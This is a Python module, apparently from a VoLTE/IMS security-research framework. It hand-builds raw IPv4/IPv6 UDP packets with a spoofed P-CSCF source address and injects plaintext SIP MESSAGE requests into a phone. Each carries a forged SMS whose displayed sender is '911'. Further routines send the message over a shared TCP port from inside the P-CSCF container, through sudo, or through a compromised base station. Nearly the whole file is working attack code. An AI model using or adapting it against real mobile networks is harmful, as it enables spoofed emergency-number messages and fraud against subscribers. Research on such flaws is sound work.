"""SMSC HTTP and raw-socket plaintext SIP MESSAGE paths."""

import json
import re
import secrets
import socket
import struct
import subprocess
import sys
import time
from pathlib import Path
from urllib.parse import urlencode

from .mutator import apply_ops_text


def send_normal(url, msisdn, destination, body="test", run=subprocess.run):
    query = urlencode({"msisdn": msisdn, "to": destination, "text": body})
    separator = "&" if "?" in url else "?"
    return run(["curl", "-fsS", url + separator + query], check=True, capture_output=True, text=True)


def _checksum(data):
    if len(data) % 2:
        data += b"\0"
    total = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    total = (total >> 16) + (total & 0xffff)
    total += total >> 16
    return (~total) & 0xffff


def _is_ipv6(address):
    return ":" in str(address)


def _host(address):
    """An address as a SIP URI or a host:port pair writes it: IPv6 goes in brackets."""
    return f"[{address}]" if _is_ipv6(address) else str(address)


def build_udp6_packet(source_ip, destination_ip, source_port, destination_port, payload):
    """IPv6 has no header checksum or IP ID, and its UDP checksum is mandatory (RFC 8200 8.1)."""
    payload = payload.encode() if isinstance(payload, str) else payload
    src = socket.inet_pton(socket.AF_INET6, source_ip)
    dst = socket.inet_pton(socket.AF_INET6, destination_ip)
    udp_length = 8 + len(payload)
    udp_header = struct.pack("!HHHH", int(source_port), int(destination_port), udp_length, 0)
    pseudo = src + dst + struct.pack("!IBBBB", udp_length, 0, 0, 0, socket.IPPROTO_UDP)
    udp_sum = _checksum(pseudo + udp_header + payload) or 0xffff
    udp_header = struct.pack("!HHHH", int(source_port), int(destination_port), udp_length, udp_sum)
    ip_header = struct.pack("!IHBB16s16s", 0x60000000, udp_length, socket.IPPROTO_UDP, 64, src, dst)
    return ip_header + udp_header + payload


def build_udp_packet(source_ip, destination_ip, source_port, destination_port, payload, identification=None):
    payload = payload.encode() if isinstance(payload, str) else payload
    src = socket.inet_aton(source_ip)
    dst = socket.inet_aton(destination_ip)
    udp_length = 8 + len(payload)
    udp_header = struct.pack("!HHHH", int(source_port), int(destination_port), udp_length, 0)
    pseudo = src + dst + struct.pack("!BBH", 0, socket.IPPROTO_UDP, udp_length)
    udp_sum = _checksum(pseudo + udp_header + payload)
    if udp_sum == 0:
        udp_sum = 0xffff
    udp_header = struct.pack("!HHHH", int(source_port), int(destination_port), udp_length, udp_sum)
    total_length = 20 + udp_length
    identification = identification if identification is not None else secrets.randbelow(65536)
    ip_header = struct.pack("!BBHHHBBH4s4s", 0x45, 0, total_length, identification, 0x4000,
                            64, socket.IPPROTO_UDP, 0, src, dst)
    ip_header = ip_header[:10] + struct.pack("!H", _checksum(ip_header)) + ip_header[12:]
    return ip_header + udp_header + payload


# GSM 03.38 default alphabet; characters outside it are sent as "?".
GSM7_BASIC = ("@£$¥èéùìòÇ\nØø\rÅåΔ_ΦΓΛΩΠΨΣΘΞ\x1bÆæßÉ !\"#¤%&'()*+,-./0123456789:;<=>?"
              "¡ABCDEFGHIJKLMNOPQRSTUVWXYZÄÖÑÜ§¿abcdefghijklmnopqrstuvwxyzäöñüà")
# Sender shown on the handset for every injected SMS (TP-OA, national number, TON/NPI 0x81).
SMS_ORIGINATOR = "911"
SMSC_ADDRESS = "+821000000000"


def _semi_octets(digits):
    digits = digits + ("F" if len(digits) % 2 else "")
    return bytes(int(digits[index + 1] + digits[index], 16) for index in range(0, len(digits), 2))


def _ton_npi(number):
    return 0x91 if number.startswith("+") else 0x81


def _gsm7_pack(text):
    septets = [GSM7_BASIC.find(char) if char in GSM7_BASIC else GSM7_BASIC.index("?") for char in text]
    packed, carry, bits = bytearray(), 0, 0
    for septet in septets:
        carry |= septet << bits
        bits += 7
        while bits >= 8:
            packed.append(carry & 0xFF)
            carry >>= 8
            bits -= 8
    if bits:
        packed.append(carry & 0xFF)
    return len(septets), bytes(packed)


def build_sms_deliver_rpdu(text, originator=SMS_ORIGINATOR, smsc=SMSC_ADDRESS, reference=None, now=None):
    """RP-DATA (network to MS, TS 24.011) carrying an SMS-DELIVER TPDU (TS 23.040)."""
    oa_digits = originator.lstrip("+")
    stamp = time.gmtime(now)
    scts = _semi_octets(time.strftime("%y%m%d%H%M%S", stamp)) + b"\x00"
    septet_count, user_data = _gsm7_pack(text)
    tpdu = (bytes([0x04, len(oa_digits), _ton_npi(originator)]) + _semi_octets(oa_digits)
            + b"\x00\x00" + scts + bytes([septet_count]) + user_data)
    rp_oa = bytes([_ton_npi(smsc)]) + _semi_octets(smsc.lstrip("+"))
    reference = secrets.randbelow(256) if reference is None else reference
    return (bytes([0x01, reference, len(rp_oa)]) + rp_oa + b"\x00"
            + bytes([len(tpdu)]) + tpdu)


def build_sip_message(source_uri, destination_uri, source_ip, source_port, body="test", call_id=None, cseq=1,
                      transport="UDP"):
    call_id = call_id or f"{secrets.token_hex(10)}@imseption"
    branch = secrets.token_hex(8)
    body_bytes = build_sms_deliver_rpdu(body)
    message = (
        f"MESSAGE {destination_uri} SIP/2.0\r\n"
        f"Via: SIP/2.0/{transport.upper()} {_host(source_ip)}:{source_port};branch=z9hG4bK{branch}\r\n"
        "Max-Forwards: 70\r\n"
        f"From: <{source_uri}>;tag={secrets.token_hex(5)}\r\n"
        f"To: <{destination_uri}>\r\n"
        f"Call-ID: {call_id}\r\n"
        f"CSeq: {cseq} MESSAGE\r\n"
        "Content-Type: application/vnd.3gpp.sms\r\n"
        f"Content-Length: {len(body_bytes)}\r\n\r\n"
    ).encode("utf-8") + body_bytes
    return message


def _sip_identity(message):
    headers = message.split(b"\r\n\r\n", 1)[0].decode("utf-8", errors="replace")
    call_id_match = re.search(r"(?im)^Call-ID\s*:\s*([^\r\n]+)", headers)
    cseq_match = re.search(r"(?im)^CSeq\s*:\s*(\d+)\b", headers)
    return call_id_match.group(1).strip() if call_id_match else None, (
        int(cseq_match.group(1)) if cseq_match else None
    )


def _build_plain(source_ip, source_port, imsi, body, realm, headers, call_id, transport="UDP"):
    source_uri = f"sip:imseption@{realm}"
    destination_uri = f"sip:{imsi}@{realm}"
    call_id = call_id or f"{secrets.token_hex(10)}@imseption"
    sip = build_sip_message(source_uri, destination_uri, source_ip, source_port, body, call_id=call_id,
                            transport=transport)
    if headers:
        # The RP-DATA body is binary; mutate only the header block.
        head, body_bytes = sip.split(b"\r\n\r\n", 1)
        mutated = apply_ops_text(head.decode("utf-8") + "\r\n\r\n", {"headers": headers})
        sip = mutated.split("\r\n\r\n", 1)[0].encode("utf-8") + b"\r\n\r\n" + body_bytes
    return sip


def send_plain(source_ip, source_port, destination_ip, destination_port, imsi, body="test", realm="imseption.invalid",
               headers=None, sock_factory=socket.socket, call_id=None, identification=None):
    identification = identification if identification is not None else secrets.randbelow(65536)
    sip = _build_plain(source_ip, source_port, imsi, body, realm, headers, call_id)
    message_call_id, message_cseq = _sip_identity(sip)
    if _is_ipv6(destination_ip):
        # No IP ID exists to recognise the packet by, so the delivery check matches on Call-ID/CSeq.
        identification = None
        packet = build_udp6_packet(source_ip, destination_ip, source_port, destination_port, sip)
        sock = sock_factory(socket.AF_INET6, socket.SOCK_RAW, socket.IPPROTO_RAW)
        target = (destination_ip, 0)  # a raw IPv6 socket rejects a non-zero port
    else:
        packet = build_udp_packet(source_ip, destination_ip, source_port, destination_port, sip,
                                  identification=identification)
        sock = sock_factory(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
        target = (destination_ip, int(destination_port))
    try:
        if not _is_ipv6(destination_ip):
            sock.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        sock.sendto(packet, target)
    finally:
        sock.close()
    return {"source": f"{_host(source_ip)}:{source_port}",
            "destination": f"{_host(destination_ip)}:{destination_port}",
            "bytes": len(sip), "sent_at": time.time(), "call_id": message_call_id, "cseq": message_cseq,
            "ip_id": identification}


# Runs inside the P-CSCF container, where the P-CSCF address is local: a TCP connection
# cannot be spoofed from the host the way the raw UDP sender does. Kamailio holds the
# listening socket on port 5060 with SO_REUSEPORT (tcp_reuse_port=yes), so the sender sets
# the same option to share that source port; if the bind still fails, or the UE's own
# connection to Kamailio already uses the same port pair (iPhone registers from 5060 to
# 5060), the kernel picks one.
# The UE answers on the same connection (RFC 3261 18.2.2), so the Via port does not route it.
_TCP_SEND_SCRIPT = """
import json, socket, sys
src, sport, dst, dport, timeout = sys.argv[1], int(sys.argv[2]), sys.argv[3], int(sys.argv[4]), float(sys.argv[5])
data = sys.stdin.buffer.read()
import errno
def connect(port):
    sock = socket.socket(socket.AF_INET6 if ":" in dst else socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEPORT, 1)
    try:
        sock.bind((src, port))
    except OSError:
        sock.bind((src, 0))
    sock.settimeout(timeout)
    sock.connect((dst, dport))
    return sock
try:
    try:
        sock = connect(sport)
    except OSError as exc:  # the UE's own connection to Kamailio already uses this port pair
        if exc.errno != errno.EADDRNOTAVAIL:
            raise
        sock = connect(0)
except OSError as exc:
    print(json.dumps({"error": "TCP connect to %s:%d failed: %s" % (dst, dport, exc)}))
    sys.exit(1)
sock.sendall(data)
local = sock.getsockname()[:2]
if ":" in local[0]:
    local = ("[%s]" % local[0], local[1])
reply = ""
try:
    reply = sock.recv(4096).split(b"\\r\\n", 1)[0].decode("ascii", "replace")
except OSError as exc:  # the MESSAGE is already sent; a timeout or reset only means no reply
    reply = "" if isinstance(exc, socket.timeout) else "no reply: %s" % exc
sock.close()
print(json.dumps({"source": "%s:%d" % local, "reply": reply}))
"""


def send_plain_tcp(source_ip, source_port, destination_ip, destination_port, imsi, body="test",
                   realm="imseption.invalid", headers=None, pcscf_container="pcscf", run=subprocess.run,
                   call_id=None, reply_timeout_s=2):
    """Send the plaintext MESSAGE over a new TCP connection from the P-CSCF container."""
    sip = _build_plain(source_ip, source_port, imsi, body, realm, headers, call_id, transport="TCP")
    message_call_id, message_cseq = _sip_identity(sip)
    command = ["docker", "exec", "-i", pcscf_container, "python3", "-c", _TCP_SEND_SCRIPT,
               source_ip, str(source_port), destination_ip, str(destination_port), str(reply_timeout_s)]
    try:
        result = run(command, input=sip, check=False, capture_output=True)
    except FileNotFoundError as exc:
        raise RuntimeError(f"plaintext TCP MESSAGE sender could not run docker exec: {exc}") from exc
    stdout = (getattr(result, "stdout", b"") or b"").decode("utf-8", errors="replace")
    stderr = (getattr(result, "stderr", b"") or b"").decode("utf-8", errors="replace")
    try:
        outcome = json.loads(stdout.strip().splitlines()[-1]) if stdout.strip() else {}
    except json.JSONDecodeError:
        outcome = {}
    if getattr(result, "returncode", 0):
        detail = outcome.get("error") or stderr.strip() or stdout.strip() or f"exit status {result.returncode}"
        raise RuntimeError(f"plaintext TCP MESSAGE sender failed in {pcscf_container}: {detail}")
    # The kernel inside the container picks the IP ID, so the delivery check matches on Call-ID/CSeq.
    return {"source": outcome.get("source", f"{_host(source_ip)}:{source_port}"),
            "destination": f"{_host(destination_ip)}:{destination_port}", "bytes": len(sip), "sent_at": time.time(),
            "call_id": message_call_id, "cseq": message_cseq, "ip_id": None, "transport": "tcp",
            "reply": outcome.get("reply", "")}


def _send_plain_as_root(*, source_ip, source_port, destination_ip, destination_port, imsi, body, realm, headers,
                        run=subprocess.run, interpreter=sys.executable):
    root = Path(__file__).resolve().parents[2]
    command = ["sudo", "-n", interpreter, "-m", "dl_framework.lib.sender_cli",
               f"--source-ip={source_ip}", f"--source-port={source_port}",
               f"--destination-ip={destination_ip}", f"--destination-port={destination_port}",
               f"--imsi={imsi}", f"--body={body}", f"--realm={realm}",
               f"--headers={json.dumps(headers or [])}"]
    try:
        result = run(command, check=False, capture_output=True, text=True, cwd=root)
    except FileNotFoundError as exc:
        raise RuntimeError(f"plaintext MESSAGE sender could not run through sudo -n: {exc}") from exc
    returncode = getattr(result, "returncode", 0)
    stdout = getattr(result, "stdout", "") or ""
    stderr = getattr(result, "stderr", "") or ""
    if returncode:
        detail = stderr.strip() or stdout.strip() or f"exit status {returncode}"
        if "password" in detail.lower() or "terminal" in detail.lower():
            detail = f"sudo_credential_expired: {detail}"
        raise RuntimeError(f"plaintext MESSAGE sender failed through sudo -n: {detail}")
    try:
        return json.loads(stdout) if stdout.strip() else {"sent": True}
    except json.JSONDecodeError as exc:
        raise RuntimeError("plaintext MESSAGE sender returned invalid result JSON") from exc


def send_from_enb(source_ip, source_port, destination_ip, destination_port, imsi, body="test",
                  realm="imseption.invalid", headers=None, transport="udp", deliver=None):
    """Build the plaintext MESSAGE and let the compromised eNB put it on the radio to the UE."""
    sip = _build_plain(source_ip, source_port, imsi, body, realm, headers, None,
                       transport="TCP" if transport == "tcp" else "UDP")
    message_call_id, message_cseq = _sip_identity(sip)
    outcome = deliver(sip, src=source_ip, sport=source_port, dst=destination_ip, dport=destination_port,
                      transport=transport)
    return {**outcome, "bytes": len(sip), "call_id": message_call_id, "cseq": message_cseq}


def send_message(spec, *, url, msisdn, destination=None, imsi, ue_ip, pcscf_ip, port_c=None, port_s=None, run=subprocess.run,
                 realm="imseption.invalid", case=None, transport="udp", pcscf_container="pcscf", pcscf_port=5060,
                 deliver=None):
    # `from: '5060'` is the P-CSCF's plain SIP port, which a carrier profile may move (KT_KR: 5080).
    # `to: '5060'` is the UE's own plain SIP port and stays as written.
    source_port = port_c if spec["from"] == "port-c" else int(spec["from"])
    if source_port == 5060:
        source_port = pcscf_port
    destination_port = port_c if spec["to"] == "port-c" else port_s if spec["to"] == "port-s" else int(spec["to"])
    if source_port is None or destination_port is None:
        raise ValueError("port-c and port-s must be discovered from Security-Client before sending MESSAGE")
    headers = (case or {}).get("headers", []) if (case or {}).get("target") == "MESSAGE" else []
    if spec.get("protected"):
        if headers:
            raise ValueError("target MESSAGE header operations require protected: false")
        return send_normal(url, msisdn, destination or imsi, spec.get("body", "test"), run=run)
    if deliver is not None:
        return send_from_enb(pcscf_ip, source_port, ue_ip, destination_port, imsi, spec.get("body", "test"),
                             realm=realm, headers=headers, transport=str(transport).lower(), deliver=deliver)
    if str(transport).lower() == "tcp":
        # A UE registered over TCP may have no UDP listener, so the MESSAGE follows its transport.
        return send_plain_tcp(pcscf_ip, source_port, ue_ip, destination_port, imsi, spec.get("body", "test"),
                              realm=realm, headers=headers, pcscf_container=pcscf_container, run=run)
    try:
        refreshed = run(["sudo", "-n", "-v"], check=False, capture_output=True, text=True)
    except (FileNotFoundError, subprocess.CalledProcessError) as exc:
        detail = getattr(exc, "stderr", "") or str(exc)
        raise RuntimeError(f"sudo_credential_expired: {detail}") from exc
    if getattr(refreshed, "returncode", 0):
        detail = (getattr(refreshed, "stderr", "") or getattr(refreshed, "stdout", "") or "sudo -n -v failed").strip()
        raise RuntimeError(f"sudo_credential_expired: {detail}")
    return _send_plain_as_root(
        source_ip=pcscf_ip, source_port=source_port, destination_ip=ue_ip,
        destination_port=destination_port, imsi=imsi, body=spec.get("body", "test"),
        realm=realm, headers=headers, run=run,
    )
